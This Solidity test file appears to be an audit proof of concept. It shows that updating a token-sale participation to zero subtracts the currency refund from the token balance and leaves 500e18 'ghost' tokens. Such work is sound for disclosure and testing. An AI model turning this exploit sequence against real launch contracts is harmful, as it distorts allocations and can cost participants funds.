// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L06_r1 is ExhibitHarness {
    bytes32 private constant GROUP = keccak256("L06_GROUP");
    bytes32 private constant USER = keccak256("L06_USER");
    bytes32 private constant PART1 = keccak256("L06_PART1");
    bytes32 private constant PART2 = keccak256("L06_PART2");
    bytes32 private constant PART3 = keccak256("L06_PART3");
    uint256 private constant TOKEN_AMOUNT = 1000e18;
    uint256 private constant PRICE_BPS = 5e17; // 0.5 currency per token

    function _sign(bytes memory encoded) private view returns (bytes memory) {
        bytes32 structHash = keccak256(encoded);
        bytes32 messageHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(admin.privateKey, messageHash);
        return abi.encodePacked(r, s, v);
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: PRICE_BPS, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP, address(currency), cfg, settings);
    }

    function _participate(address user) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            launchParticipationId: PART1,
            userId: USER,
            userAddress: user,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        vm.startPrank(user);
        currency.approve(address(launch), 500e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateSame(address user) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART1,
            newLaunchParticipationId: PART2,
            userId: USER,
            userAddress: user,
            tokenAmount: TOKEN_AMOUNT,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        vm.prank(user);
        launch.updateParticipation(req, sig);
    }

    function _updateToZero(address user) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP,
            prevLaunchParticipationId: PART2,
            newLaunchParticipationId: PART3,
            userId: USER,
            userAddress: user,
            tokenAmount: 0,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        vm.prank(user);
        launch.updateParticipation(req, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);

        _createGroup();
        _participate(user1);

        // Control: identical tokenAmount update must not alter user token accounting.
        _updateSame(user1);
        assertEq(
            launch.getUserTokensByLaunchGroup(GROUP, USER),
            TOKEN_AMOUNT,
            "identical update changed user token balance"
        );

        // Attack: full cancel via update path with tokenAmount = 0.
        // The contract subtracts the currency refund (500e18) from the token balance (1000e18),
        // leaving 500e18 ghost userTokens instead of zero.
        _updateToZero(user1);
        uint256 ghostTokens = launch.getUserTokensByLaunchGroup(GROUP, USER);
        assertGt(ghostTokens, 0, "no ghost userTokens after zero-token update");
        assertEq(ghostTokens, 500e18, "unexpected ghost token amount");
    }
}
